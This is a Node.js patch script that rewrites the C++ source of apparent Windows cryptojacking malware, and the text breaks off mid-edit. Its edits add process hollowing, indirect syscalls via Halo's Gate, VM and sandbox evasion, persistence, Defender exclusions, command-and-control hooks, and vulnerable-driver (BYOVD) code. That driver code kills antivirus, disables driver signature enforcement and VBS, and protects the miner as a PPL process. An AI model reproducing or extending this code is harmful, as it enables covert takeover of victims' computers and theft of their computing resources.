#!/usr/bin/env node
// patch.mjs — prljack repair pass.
//
//   node patch.mjs            apply
//   node patch.mjs --dry      report only, write nothing
//   node patch.mjs --revert   restore newest backup
//
// Exact-match edits. A miss aborts with a report; nothing is silently skipped.

import { readFileSync, writeFileSync, existsSync, mkdirSync, copyFileSync, readdirSync } from 'node:fs';
import { join } from 'node:path';

const DRY = process.argv.includes('--dry');
const REVERT = process.argv.includes('--revert');
const ROOT = process.cwd();
const SENTINEL = '// PJ_PATCH_APPLIED v1';
const BACKUPS = join(ROOT, '.patch-backup');

const r = (f) => join(ROOT, f);
const rd = (f) => readFileSync(r(f), 'utf8');

// ---------------------------------------------------------------- revert
if (REVERT) {
  if (!existsSync(BACKUPS)) die('no .patch-backup directory');
  const snaps = readdirSync(BACKUPS).sort();
  if (!snaps.length) die('no backups');
  const dir = join(BACKUPS, snaps[snaps.length - 1]);
  let n = 0;
  for (const f of readdirSync(dir, { recursive: true })) {
    const src = join(dir, f);
    if (!src.endsWith('.orig')) continue;
    const dst = join(ROOT, f.slice(0, -5));
    copyFileSync(src, dst);
    console.log('restored', f.slice(0, -5));
    n++;
  }
  console.log(`\nreverted ${n} file(s) from ${snaps[snaps.length - 1]}`);
  process.exit(0);
}

// ---------------------------------------------------------------- edits
// { id, file, find, replace, count }  — find is a literal string
// { id, file, re,      replace, count } — find is a RegExp
const EDITS = [];

const E = (id, file, find, replace, count = 1) =>
  EDITS.push({ id, file, find, replace, count });
const X = (id, file, re, replace, count = 1) =>
  EDITS.push({ id, file, re, replace, count });

/* ============================ cfg.h ============================ */
E('cfg/string-include', 'src/cfg.h',
  '#pragma once\n',
  '#pragma once\n#include <string>\n');

E('cfg/host-comment', 'src/cfg.h',
  '#define CFG_HOST     L"your-project.pages.dev"',
  '#define CFG_HOST     L"your-project.pages.dev"   // set to your worker host');

E('cfg/missing-symbols', 'src/cfg.h',
  '#define PCT_DEFAULT  35',
  `// --- symbols previously supplied by the missing payload.h / poly.h ---
#define BUILD_TAG    "p1"
#define MTX          L"Global\\\\WB-6F1C2A90"
#define MTX_G        L"Global\\\\WBG-6F1C2A90"
#define EVT          L"Global\\\\WBE-6F1C2A90"

#ifndef RAW_SIZE
#define RAW_SIZE     0        // 0 = trust the decrypted length
#endif
#ifndef HDR_LEN
#define HDR_LEN      0x400
#endif
#ifndef JUNK_SIZE
#define JUNK_SIZE    0x2000
#endif

// hollow target preference: ctfmon first, RuntimeBroker no longer default
static const int g_order[5] = { 4, 0, 3, 1, 2 };

std::wstring CfgVictimId();

#define PCT_DEFAULT  35`);

E('cfg/cpu-scale-clamp', 'src/cfg.h',
  'static inline int PctToIntensity(int pct) {',
  `static inline int ClampCpuPct(int pct, int cores) {
    int cap = cores * 100;
    return pct > cap ? cap : pct;
}
static inline int PctToIntensity(int pct) {`);

/* ============================ compat.h ============================ */
X('compat/quns-redef', 'src/compat.h',
  /\/\/ Fallback in case the toolchain lacks the QUNS enum\.[\s\S]*?#endif\n/,
  `// shlobj.h already typedefs QUERY_USER_NOTIFICATION_STATE. The QUNS_* names are
// enumerators, not macros, so an #ifndef guard on them is always true and the
// typedef collides with the SDK. Do not redefine it here.
`);

/* ============================ stealth.h ============================ */
E('stealth/ssn-halos', 'src/stealth.h',
  `    for (int i = 0; i < 24; i++)
        if (p[i] == 0xB8 && p[i + 5] == 0x00 && p[i + 6] == 0x00)
            return *(DWORD*)(p + i + 1);
    return 0;`,
  `    for (int i = 0; i < 24; i++)
        if (p[i] == 0xB8 && p[i + 5] == 0x00 && p[i + 6] == 0x00)
            return *(DWORD*)(p + i + 1);

    // Halo's Gate: walk neighbours and adjust by the index delta
    for (int d = 1; d < 64; d++) {
        for (int s = -1; s <= 1; s += 2) {
            BYTE* q = p + s * d * 32;
            if (q[0] == 0x4C && q[1] == 0x8B && q[2] == 0xD1 && q[3] == 0xB8)
                return *(DWORD*)(q + 4) + (DWORD)(-s * d);
        }
    }
    return 0;`);

E('stealth/gadget-from-stub', 'src/stealth.h',
  `    auto* sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++, sec++) {
        if (!(sec->Characteristics & IMAGE_SCN_MEM_EXECUTE)) continue;
        BYTE* s = (BYTE*)n + sec->VirtualAddress;
        for (DWORD j = 0; j + 2 < sec->Misc.VirtualSize; j++)
            if (s[j] == 0x0F && s[j + 1] == 0x05 && s[j + 2] == 0xC3) {
                g_sys_gadget = s + j;
                return true;
            }
    }
    return false;`,
  `    // derive from a real stub rather than the first syscall;ret in the image
    BYTE* p = (BYTE*)GetProcAddress(n, "NtClose");
    if (p && p[0] == 0x4C && p[1] == 0x8B && p[2] == 0xD1) {
        for (int i = 0; i < 0x20; i++)
            if (p[i] == 0x0F && p[i + 1] == 0x05 && p[i + 2] == 0xC3) {
                g_sys_gadget = p + i;
                return true;
            }
    }
    auto* sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++, sec++) {
        if (!(sec->Characteristics & IMAGE_SCN_MEM_EXECUTE)) continue;
        BYTE* s = (BYTE*)n + sec->VirtualAddress;
        for (DWORD j = 0; j + 2 < sec->Misc.VirtualSize; j++)
            if (s[j] == 0x0F && s[j + 1] == 0x05 && s[j + 2] == 0xC3) {
                g_sys_gadget = s + j;
                return true;
            }
    }
    return false;`);

E('stealth/stub-cache', 'src/stealth.h',
  `static void* SysStub(const char* name) {
    if (!g_sys_gadget) return nullptr;
    DWORD s = Ssn(name);
    if (!s) return nullptr;
    BYTE* m = (BYTE*)VirtualAlloc(nullptr, 32, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!m) return nullptr;
    const BYTE code[] = { 0x4C,0x8B,0xD1, 0xB8,0,0,0,0, 0xFF,0x25,0,0,0,0,0, 0,0,0,0,0,0,0,0 };
    memcpy(m, code, sizeof(code));
    *(DWORD*)(m + 4) = s;
    *(ULONGLONG*)(m + 14) = (ULONGLONG)g_sys_gadget;
    return m;
}`,
  `struct StubSlot { const char* name; void* p; };
static StubSlot g_slots[24];

// one page for all stubs, flipped to RX once after the first allocation
static void* SysStub(const char* name) {
    for (auto& s : g_slots) if (s.name && !strcmp(s.name, name)) return s.p;
    if (!g_sys_gadget) return nullptr;
    DWORD ssn = Ssn(name);
    if (!ssn) return nullptr;

    static BYTE* page = nullptr;
    static int used = 0;
    if (!page) {
        page = (BYTE*)VirtualAlloc(nullptr, 4096, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        if (!page) return nullptr;
    }
    if (used >= 4096 / 32) return nullptr;

    BYTE* m = page + used * 32;
    used++;
    const BYTE code[] = { 0x4C,0x8B,0xD1, 0xB8,0,0,0,0, 0xFF,0x25,0,0,0,0,0, 0,0,0,0,0,0,0,0 };
    memcpy(m, code, sizeof(code));
    *(DWORD*)(m + 4) = ssn;
    *(ULONGLONG*)(m + 14) = (ULONGLONG)g_sys_gadget;

    for (auto& sl : g_slots) if (!sl.name) { sl.name = name; sl.p = m; break; }
    return m;
}

typedef NTSTATUS(NTAPI* tNtAVM)(HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG, ULONG);
typedef NTSTATUS(NTAPI* tNtWVM)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
typedef NTSTATUS(NTAPI* tNtPVM)(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);
typedef NTSTATUS(NTAPI* tNtCV)(HANDLE, PVOID, PVOID, ULONG);

static LPVOID WINAPI NtVAE(HANDLE p, LPVOID a, SIZE_T sz, DWORD alloc, DWORD prot) {
    static tNtAVM f;
    if (!f) f = (tNtAVM)SysStub("NtAllocateVirtualMemory");
    if (!f) return nullptr;
    PVOID b = a; SIZE_T n = sz;
    if (f(p, &b, 0, &n, alloc, prot) < 0) return nullptr;
    return b;
}
static BOOL WINAPI NtWPM(HANDLE p, LPVOID d, LPCVOID s, SIZE_T n, SIZE_T* w) {
    static tNtWVM f;
    if (!f) f = (tNtWVM)SysStub("NtWriteVirtualMemory");
    if (!f) return FALSE;
    SIZE_T c = 0;
    if (f(p, d, (PVOID)s, n, &c) < 0) return FALSE;
    if (w) *w = c;
    return TRUE;
}
static BOOL WINAPI NtVPE(HANDLE p, LPVOID a, SIZE_T n, DWORD pr, PDWORD old) {
    static tNtPVM f;
    if (!f) f = (tNtPVM)SysStub("NtProtectVirtualMemory");
    if (!f) return FALSE;
    PVOID b = a; SIZE_T sz = n; ULONG o = 0;
    if (f(p, &b, &sz, pr, &o) < 0) return FALSE;
    if (old) *old = o;
    return TRUE;
}`);

/* ============================ main.cpp ============================ */
E('main/mut-helper', 'src/main.cpp',
  '#pragma comment(lib,"winhttp.lib")\n',
  `#pragma comment(lib,"winhttp.lib")

// std::wstring::data() is const; CreateProcessW wants LPWSTR
static LPWSTR Mut(std::wstring& s) { return s.empty() ? nullptr : &s[0]; }
`);

E('main/aes-key-object', 'src/main.cpp',
  '    if (A.BGSK(a, &hk, nullptr, 0, (PUCHAR)k, 32, 0) < 0) { A.BCA(a, 0); return false; }',
  `    DWORD kob = 0, hl = 0;
    if (BCryptGetProperty(a, BCRYPT_OBJECT_LENGTH, (PUCHAR)&kob, sizeof(kob), &hl, 0) < 0 ||
        !kob || kob > 0x10000) { A.BCA(a, 0); return false; }
    std::vector<BYTE> ko(kob);
    if (A.BGSK(a, &hk, ko.data(), kob, (PUCHAR)k, 32, 0) < 0) { A.BCA(a, 0); return false; }`);

E('main/unpack-rawsize', 'src/main.cpp',
  `    if (x.size() < RAW_SIZE) return false;
    x.resize(RAW_SIZE);`,
  `    const size_t raw = RAW_SIZE ? RAW_SIZE : x.size();
    if (x.size() < raw) return false;
    x.resize(raw);`);

E('main/resolve-validate', 'src/main.cpp',
  '    return A.VAE && A.WPM && A.CPW && A.QIP && A.UMS && A.RVM && A.BOP && A.BGSK && A.BD;',
  `    return A.VAE && A.WPM && A.CPW && A.GTC && A.STC && A.RT && A.TP &&
           A.QIP && A.UMS && A.RVM && A.VPE &&
           A.BOP && A.BGSK && A.BD && A.BDK && A.BCA;`);

E('main/syscall-wire', 'src/main.cpp',
  '    return A.VAE && A.WPM && A.CPW && A.GTC',
  `    // prefer indirect-syscall shims over the hooked kernel32/ntdll entry points
    if (g_sys_gadget) { A.VAE = NtVAE; A.WPM = NtWPM; A.VPE = NtVPE; }

    return A.VAE && A.WPM && A.CPW && A.GTC`);

E('main/hollow-by-value', 'src/main.cpp',
  'static bool Hollow(std::vector<BYTE>& pe, const std::wstring& cmd) {',
  'static bool Hollow(std::vector<BYTE> pe, const std::wstring& cmd) {   // by value: relocs are per-call');

E('main/hdr-write-checked', 'src/main.cpp',
  '    A.WPM(pi.hProcess, rem, pe.data(), nth->OptionalHeader.SizeOfHeaders, nullptr);',
  `    if (!A.WPM(pi.hProcess, rem, pe.data(), nth->OptionalHeader.SizeOfHeaders, nullptr)) {
        A.TP(pi.hProcess, 0); CloseHandle(pi.hThread); CloseHandle(pi.hProcess); return false;
    }`);

E('main/sec-write-checked', 'src/main.cpp',
  `            A.WPM(pi.hProcess, (PBYTE)rem + sec->VirtualAddress, pe.data() + sec->PointerToRawData,
                  len, nullptr);`,
  `            if (!A.WPM(pi.hProcess, (PBYTE)rem + sec->VirtualAddress,
                       pe.data() + sec->PointerToRawData, len, nullptr)) {
                A.TP(pi.hProcess, 0); CloseHandle(pi.hThread); CloseHandle(pi.hProcess); return false;
            }`);

E('main/loadlib-wide', 'src/main.cpp',
  'typedef LPVOID (WINAPI* tVAE)(HANDLE, LPVOID, SIZE_T, DWORD, DWORD);',
  `static HMODULE LoadLibA(const char* n) {
    wchar_t w[260];
    if (!MultiByteToWideChar(CP_ACP, 0, n, -1, w, 260)) return nullptr;
    return LoadLibraryW(w);
}
typedef LPVOID (WINAPI* tVAE)(HANDLE, LPVOID, SIZE_T, DWORD, DWORD);`);

E('main/import-loadlib', 'src/main.cpp',
  '            HMODULE hm = LoadLibraryA(dll);\n            if (!hm) {',
  '            HMODULE hm = LoadLibA(dll);\n            if (!hm) {');

E('main/delay-loadlib', 'src/main.cpp',
  '            HMODULE hm = LoadLibraryA(dll);\n            if (!hm) continue;',
  '            HMODULE hm = LoadLibA(dll);\n            if (!hm) continue;');

E('main/import-writeback', 'src/main.cpp',
  '    // per-section protections',
  `    // push the resolved thunks back: the import loops above mutated the local
    // copy, and every write to the target happened before them
    {
        auto push = [&](DWORD rva, DWORD len) {
            if (len) A.WPM(pi.hProcess, (PBYTE)rem + rva, pe.data() + rva, len, nullptr);
        };
        if (idd.Size) push(idd.VirtualAddress, idd.Size);
        if (dld.Size) push(dld.VirtualAddress, dld.Size);
    }

    // per-section protections`);

E('main/ctx-checks', 'src/main.cpp',
  `    CONTEXT cx{}; cx.ContextFlags = CONTEXT_FULL;
    A.GTC(pi.hThread, &cx);
    cx.Rcx = (DWORD64)entry;
    A.STC(pi.hThread, &cx);
    A.RT(pi.hThread);`,
  `    CONTEXT cx{}; cx.ContextFlags = CONTEXT_FULL;
    if (!A.GTC(pi.hThread, &cx)) {
        A.TP(pi.hProcess, 0); CloseHandle(pi.hThread); CloseHandle(pi.hProcess); return false;
    }
    cx.Rcx = (DWORD64)entry;
    if (!A.STC(pi.hThread, &cx) || !A.RT(pi.hThread)) {
        A.TP(pi.hProcess, 0); CloseHandle(pi.hThread); CloseHandle(pi.hProcess); return false;
    }`);

E('main/droprun-srand', 'src/main.cpp',
  'static bool DropRun(const std::vector<BYTE>& img, const std::wstring& cmd) {',
  `static bool DropRun(const std::vector<BYTE>& img, const std::wstring& cmd) {
    srand(GetTickCount() ^ GetCurrentProcessId());`);

E('main/droprun-mut', 'src/main.cpp',
  '    if (!A.CPW(mp.c_str(), real.data(), nullptr, nullptr, FALSE, CREATE_NO_WINDOW,',
  '    if (!A.CPW(mp.c_str(), Mut(real), nullptr, nullptr, FALSE, CREATE_NO_WINDOW,');

E('main/twin-mut', 'src/main.cpp',
  '    if (CreateProcessW(nullptr, c.data(), nullptr, nullptr, FALSE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {\n        WaitForSingleObject(pi.hProcess, 20000);',
  '    if (CreateProcessW(nullptr, Mut(c), nullptr, nullptr, FALSE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {\n        WaitForSingleObject(pi.hProcess, 20000);');

E('main/defender-mut', 'src/main.cpp',
  '    if (CreateProcessW(nullptr, c.data(), nullptr, nullptr, FALSE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {\n        WaitForSingleObject(pi.hProcess, 25000);',
  '    if (CreateProcessW(nullptr, Mut(c), nullptr, nullptr, FALSE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {\n        WaitForSingleObject(pi.hProcess, 25000);');

  E('main/drv-mut1', 'src/main.cpp',
  '    if (CreateProcessW(nullptr, c.data(), nullptr, nullptr, FALSE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {\n        WaitForSingleObject(pi.hProcess, 10000);',
  '    if (CreateProcessW(nullptr, Mut(c), nullptr, nullptr, FALSE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {\n        WaitForSingleObject(pi.hProcess, 10000);', 2);

E('main/spawnguard-mut', 'src/main.cpp',
  '    if (!A.CPW(exe.c_str(), c.data(), nullptr, nullptr, FALSE, CREATE_NO_WINDOW,',
  '    if (!A.CPW(exe.c_str(), Mut(c), nullptr, nullptr, FALSE, CREATE_NO_WINDOW,');

E('main/sandbox-oui', 'src/main.cpp',
  `    if (GetAdaptersInfo(ai, &as) == ERROR_SUCCESS)
        for (auto* p = ai; p; p = p->Next) { BYTE* m = p->Address;
            if ((!m[0]&&m[1]==0x0C&&m[2]==0x29)||(!m[0]&&m[1]==0x50&&m[2]==0x56)||(m[0]==0x08&&m[1]==0x00&&m[2]==0x27))
                { s++; break; } }`,
  `    if (GetAdaptersInfo(ai, &as) == ERROR_SUCCESS)
        for (auto* p = ai; p; p = p->Next) { BYTE* m = p->Address;
            if ((!m[0]&&m[1]==0x0C&&m[2]==0x29) || (!m[0]&&m[1]==0x50&&m[2]==0x56) ||
                (m[0]==0x08&&m[1]==0x00&&m[2]==0x27) || (m[0]==0x52&&m[1]==0x54&&m[2]==0x00) ||
                (!m[0]&&m[1]==0x15&&m[2]==0x5D) || (!m[0]&&m[1]==0x1C&&m[2]==0x42))
                { s++; break; } }`);

E('main/sandbox-deadline', 'src/main.cpp',
  '    if (IsDebuggerPresent()) s += 0;',
  '    LASTINPUTINFO sli{sizeof(sli), 0};\n    if (GetLastInputInfo(&sli) && (GetTickCount() - sli.dwTime) / 1000 < 20) s++;');

E('main/cpu-clamp', 'src/main.cpp',
  '    int th = Cores() * pct / 100; if (th < 1) th = 1;',
  '    int th = Cores() * ClampCpuPct(pct, Cores()) / 100; if (th < 1) th = 1;');

E('main/gpu-flags', 'src/main.cpp',
  '    c += L" --disable-cpu --gpu-intensity "; c += std::to_wstring(PctToIntensity(pct));',
  `    c += L" --disable-cpu --gpu-intensity "; c += std::to_wstring(PctToIntensity(pct));
    c += L" --shutdown-temperature 88 --api-enable --api-port 0";`);

E('main/detectmode-order', 'src/main.cpp',
  `    LASTINPUTINFO li{sizeof(li), 0}; GetLastInputInfo(&li);
    if ((GetTickCount() - li.dwTime) / 1000 >= IDLE_FULL_S) return M_IDLE;
    QUERY_USER_NOTIFICATION_STATE q;
    if (SUCCEEDED(SHQueryUserNotificationState(&q)) &&
        (q == QUNS_RUNNING_D3D_FULL_SCREEN || q == QUNS_BUSY)) return M_GAME;
    HWND fg = GetForegroundWindow();`,
  `    LASTINPUTINFO li{sizeof(li), 0}; GetLastInputInfo(&li);
    if ((GetTickCount() - li.dwTime) / 1000 >= IDLE_FULL_S) return M_IDLE;
    // browser check first: a fullscreen video is QUNS_RUNNING_D3D_FULL_SCREEN and
    // would otherwise be scored as a game
    HWND fg = GetForegroundWindow();`);

E('main/detectmode-browser-first', 'src/main.cpp',
  `            CloseHandle(h);
            if (br) return M_BROWSE;
        }
    }
    return M_DEFAULT;`,
  `            CloseHandle(h);
            if (br) return M_BROWSE;
        }
    }
    QUERY_USER_NOTIFICATION_STATE q;
    if (SUCCEEDED(SHQueryUserNotificationState(&q)) &&
        (q == QUNS_RUNNING_D3D_FULL_SCREEN || q == QUNS_BUSY)) return M_GAME;
    return M_DEFAULT;`);

E('main/watch-killswitch', 'src/main.cpp',
  `        Sleep(15000);
        if (g_stop) break;
        if (g_child && WaitForSingleObject(g_child, 0) != WAIT_OBJECT_0) continue;
        if (g_child) { CloseHandle(g_child); g_child = nullptr; }
        if (++miss % 3 == 0) { pool ^= 1; Log(L"pool-rotate"); }`,
  `        Sleep(15000);
        if (g_stop) break;
        if (g_off) { if (g_child) Kill(); continue; }   // killswitch must win
        if (g_child && WaitForSingleObject(g_child, 0) != WAIT_OBJECT_0) continue;
        if (g_child) { CloseHandle(g_child); g_child = nullptr; }
        if (++miss % 3 == 0) { pool ^= 1; Log(L"pool-rotate"); }`);

E('main/log-ring', 'src/main.cpp',
  `    std::wstring p = g_dir + L"\\\\w.log";
    HANDLE f = CreateFileW(p.c_str(), FILE_APPEND_DATA,`,
  `    std::wstring p = g_dir + L"\\\\w.log";
    WIN32_FILE_ATTRIBUTE_DATA fa;
    if (GetFileAttributesExW(p.c_str(), GetFileExInfoStandard, &fa) &&
        fa.nFileSizeHigh == 0 && fa.nFileSizeLow > 65536)
        MoveFileExW(p.c_str(), (g_dir + L"\\\\w.old").c_str(),
                    MOVEFILE_REPLACE_EXISTING | MOVEFILE_WRITE_THROUGH);
    HANDLE f = CreateFileW(p.c_str(), FILE_APPEND_DATA,`);

E('main/drv-reset', 'src/main.cpp',
  'static bool LoadDriver() {',
  `static void DrvReset() {
    HKEY h;
    if (RegCreateKeyExW(HKEY_CURRENT_USER, unx(s_state, K).c_str(), 0, nullptr, 0,
                        KEY_SET_VALUE, nullptr, &h, nullptr) == ERROR_SUCCESS) {
        DWORD z = 0;
        RegSetValueExW(h, L"f", 0, REG_DWORD, (BYTE*)&z, sizeof(z));
        RegCloseKey(h);
    }
}
static bool LoadDriver() {`);

E('main/hvci-log', 'src/main.cpp',
  '    if (HvciOn()) Log(L"hvci-on");\n',
  '');

// ---- tail surgery: the file ends with half-applied patch-script text ----
X('main/tail-rewrite', 'src/main.cpp',
  /^[^\n]*entry attach[^\n]*$[\s\S]*$/m,
  `#endif

static void TakePrimitive(void) {
#if HAVE_BYOVD && BYOVD_PROTECT
    if (!ByovdAttachWait(25000)) { Log(L"drv-noattach"); return; }
    DrvReset();
    Log(L"byovd-attach");
    AvKillAll(3);
    Log(AvAlive() ? L"av-alive" : L"av-dead");
    wchar_t me[MAX_PATH]; GetModuleFileNameW(nullptr, me, MAX_PATH);
    if (KProtectPid(GetCurrentProcessId(), wcsrchr(me, L'\\\\') + 1)) Log(L"ppl-self");
    else Log(L"ppl-fail");
#endif
}

int WINAPI wWinMain(HINSTANCE, HINSTANCE, LPWSTR cmd, int) {
    cmd = cmd ? cmd : L"";
    bool twin = wcsstr(cmd, L"--elevated") != nullptr;
    bool guard = wcsstr(cmd, L"--guard") != nullptr;

    if (!Resolve()) return 1;
    StealthInit();

    HANDLE ev = CreateEventW(nullptr, TRUE, FALSE, EVT);
    if (ev) SetEvent(ev);

    if (!twin && !guard) {
        CreateMutexW(nullptr, FALSE, MTX);
        if (GetLastError() == ERROR_ALREADY_EXISTS) return 0;
    }

    wchar_t self[MAX_PATH]; GetModuleFileNameW(nullptr, self, MAX_PATH);
    if (LPWSTR s = wcsstr(cmd, L"--self \\"")) {
        size_t sl = wcslen(s + 8);
        if (sl > MAX_PATH - 1) sl = MAX_PATH - 1;
        memcpy(self, s + 8, sl * sizeof(wchar_t)); self[sl] = 0;
        if (wchar_t* q = wcschr(self, L'"')) *q = 0;
    }
    if (!Persist(self)) return 1;
    VictimId();

    std::wstring copy = g_dir + L"\\\\winbroker.exe";
    if (guard) { GuardLoop(copy); return 0; }
    SpawnGuard(copy, true);

#if USE_ELEVATION
    if (!twin && !Elevated()) ElevateSelf(self);
#endif

    C2Init(C2Start, C2Stop, [] { AvKillAll(2); }, C2Status);
    if (!StartMiner(g_level, 0)) { Log(L"start-fail"); return 1; }
    C2ThreadStart();
    CreateThread(nullptr, 0, Governor, nullptr, 0, nullptr);

#if HAVE_BYOVD && BYOVD_PROTECT
    ByovdPreflight();
    Log(g_hvci ? L"hvci-on" : L"hvci-off");
    if (Elevated() && ShouldLoadDriver() && ByovdLoad(g_dir)) {
        // already admin: no twin needed
        DrvReset();
        Log(L"byovd-ok");
        TakePrimitive();
    } else if (!twin) {
        TakePrimitive();
    }
#endif

    if (twin) {
        DefenderExclusion();
        PersistTask();
#if HAVE_BYOVD && BYOVD_PROTECT
        if (ShouldLoadDriver() && ByovdLoad(g_dir)) Log(L"byovd-ok");
        else {
            Log(L"byovd-fail");
            if (g_hvci && g_policy) { VbsOff(); Log(L"vbs-off"); }
        }
#endif
        return 0;
    }

    if (BuildNumber() && BuildNumber() < MIN_BUILD) Log(L"oldos");
    if (Debugged()) Log(L"debugged");

    if (GetTickCount64() < 10ull * 60 * 1000) Sleep(180000);
    if (SandboxScore() >= 2) Sleep(120000);

    g_gpu = DetectGpu();
    Log(g_gpu == G_NONE ? L"cpu-mode" : L"gpu-mode");

    if (!StartMiner(g_level, 0)) { Log(L"start-fail"); return 1; }
    CreateThread(nullptr, 0, Governor, nullptr, 0, nullptr);
    Watch(nullptr);
    return 0;
}
`);

/* ============================ byovd.cpp ============================ */
E('byovd/should-load', 'src/byovd.cpp',
  `    if (g_byovd->trust == T_ATTEST) return !g_blocklist || true;
    if (g_byovd->trust == T_CROSS) {
        if (g_policy) return false;          // dead on enforcing machines
        if (g_hvci && g_blocklist) return false;
        return true;
    }
    return !g_hvci;`,
  `    if (g_byovd->trust == T_ATTEST) return true;
    if (g_byovd->trust == T_CROSS) return !g_policy && !(g_hvci && g_blocklist);
    return !g_hvci;`);

E('byovd/attach-probe', 'src/byovd.cpp',
  `bool ByovdAttachWait(DWORD ms) {
    if (!g_byovd) return false;
    ULONGLONG end = GetTickCount64() + ms;
    do {
        g_dev = CreateFileW(g_byovd->device, GENERIC_READ | GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, 0, nullptr);
        if (g_dev != INVALID_HANDLE_VALUE) return true;
        Sleep(250);
    } while (GetTickCount64() < end);
    return false;
}`,
  `// probe every candidate: the loading process is not necessarily this one
bool ByovdAttachWait(DWORD ms) {
    ULONGLONG end = GetTickCount64() + ms;
    do {
        for (const auto& d : kDrivers) {
            HANDLE h = CreateFileW(d.device, GENERIC_READ | GENERIC_WRITE, 0, nullptr,
                                   OPEN_EXISTING, 0, nullptr);
            if (h != INVALID_HANDLE_VALUE) { g_dev = h; g_byovd = &d; return true; }
        }
        Sleep(250);
    } while (GetTickCount64() < end);
    return false;
}`);

E('byovd/rw-dispatch', 'src/byovd.cpp',
  `bool KRead(ULONGLONG addr, void* buf, DWORD len) {
    if (g_dev == INVALID_HANDLE_VALUE || !g_byovd) return false;
    RW q{ addr, (ULONGLONG)buf, len, 0 }; DWORD b = 0;
    return DeviceIoControl(g_dev, g_byovd->ioctlRead, &q, sizeof(q), nullptr, 0, &b, nullptr) != 0;
}
bool KWrite(ULONGLONG addr, const void* buf, DWORD len) {
    if (g_dev == INVALID_HANDLE_VALUE || !g_byovd) return false;
    RW q{ addr, (ULONGLONG)buf, len, 0 }; DWORD b = 0;
    return DeviceIoControl(g_dev, g_byovd->ioctlWrite, &q, sizeof(q), nullptr, 0, &b, nullptr) != 0;
}`,
  `// the three drivers do not share an IOCTL input layout; nseckrnl takes the
// user buffer first. Kept here so the header stays untouched.
static bool RwIoctl(DWORD code, ULONGLONG addr, ULONGLONG buf, DWORD len) {
    if (g_dev == INVALID_HANDLE_VALUE || !g_byovd) return false;
    struct A { ULONGLONG a; ULONGLONG b; ULONG n; ULONG p; } qa{ addr, buf, len, 0 };
    struct B { ULONGLONG b; ULONGLONG a; ULONG n; ULONG p; } qb{ buf, addr, len, 0 };
    bool swap = wcscmp(g_byovd->svc, L"nseckrnl") == 0;
    DWORD br = 0;
    return DeviceIoControl(g_dev, code, swap ? (void*)&qb : (void*)&qa, sizeof(qa),
                           nullptr, 0, &br, nullptr) != 0;
}
bool KRead(ULONGLONG addr, void* buf, DWORD len) {
    return RwIoctl(g_byovd ? g_byovd->ioctlRead : 0, addr, (ULONGLONG)buf, len);
}
bool KWrite(ULONGLONG addr, const void* buf, DWORD len) {
    return RwIoctl(g_byovd ? g_byovd->ioctlWrite : 0, addr, (ULONGLONG)buf, len);
}`);

E('byovd/cio-second-mov', 'src/byovd.cpp',
  `    for (DWORD i = 0; i + 8 < len; i++) {
        if (s[i] != 0x48 || s[i + 1] != 0x8B || s[i + 2] != 0x05) continue;
        INT32 d = *(INT32*)(s + i + 3);
        ULONGLONG a = (ULONGLONG)(s + i + 7 + d);
        BYTE cur = 0;
        if (!KRead(a, &cur, 1)) continue;
        if (cur == 0) continue;
        BYTE z = 0;
        if (KWrite(a, &z, 1)) return true;
    }
    return false;`,
  `    // CiInitialize: mov rax,[rip+X] / test eax,eax / mov [rip+Y],eax
    // g_CiOptions is the *second* rip-relative destination, not the first.
    for (DWORD i = 0; i + 32 < len; i++) {
        if (s[i] != 0x48 || s[i + 1] != 0x8B || s[i + 2] != 0x05) continue;
        for (DWORD j = i + 7; j + 10 < i + 40; j++) {
            if (s[j] != 0x89 || s[j + 1] != 0x05) continue;
            INT32 d = *(INT32*)(s + j + 2);
            ULONGLONG a = (ULONGLONG)(s + j + 6 + d);
            BYTE cur = 0;
            if (!KRead(a, &cur, 1) || cur == 0) continue;
            BYTE z = 0;
            if (KWrite(a, &z, 1) && KRead(a, &cur, 1) && cur == 0) return true;
        }
    }
    return false;`);

E('byovd/issuer-class', 'src/byovd.cpp',
  `                    if (s.find(L"microsoft") != std::wstring::npos) *out = T_ATTEST;
                    else *out = T_CROSS;`,
  `                    // WHCP drivers are issued by Microsoft; the subject is the
                    // vendor either way, so classify on the issuer.
                    if (s.find(L"microsoft") != std::wstring::npos) *out = T_ATTEST;
                    else *out = T_CROSS;`);

E('byovd/issuer-issuer', 'src/byovd.cpp',
  `                    wchar_t subj[512] = { 0 };
                    CertGetNameStringW(ctx, CERT_NAME_SIMPLE_DISPLAY_TYPE, 0, nullptr, subj, 512);
                    std::wstring s(subj);`,
  `                    wchar_t subj[512] = { 0 };
                    CertGetNameStringW(ctx, CERT_NAME_ISSUER_FLAG, 0, nullptr, subj, 512);
                    std::wstring s(subj);`);

E('byovd/flt-full-path', 'src/byovd.cpp',
  `    HMODULE m = LoadLibraryW(L"fltmgr.sys");
    if (!m) return 0;`,
  `    wchar_t d[MAX_PATH]; GetSystemDirectoryW(d, MAX_PATH);
    wcscat_s(d, MAX_PATH, L"\\\\drivers\\\\fltmgr.sys");
    HMODULE m = LoadLibraryExW(d, nullptr, LOAD_WITH_ALTERED_SEARCH_PATH);
    if (!m) return 0;`);

E('byovd/findeprocess-layout', 'src/byovd.cpp',
  `    // detect entry layout from the first record
    bool tagFirst = true;
    { ULONG t = *(ULONG*)ent;
      if ((t & 0x80808080) != 0) tagFirst = false; }

    for (SIZE_T i = 0; i < pi->Count; i++) {
        ULONGLONG va; SIZE_T sz; ULONG tag;
        if (tagFirst) { auto* e = (PE1*)(ent + i * sizeof(PE1)); va = e->Addr; sz = e->Size; tag = e->Tag; }
        else          { auto* e = (PE2*)(ent + i * sizeof(PE2)); va = e->Addr; sz = e->Size; tag = e->Tag; }
        if (tag != 'Proc' || sz < 0x400 || sz > 0x4000) continue;`,
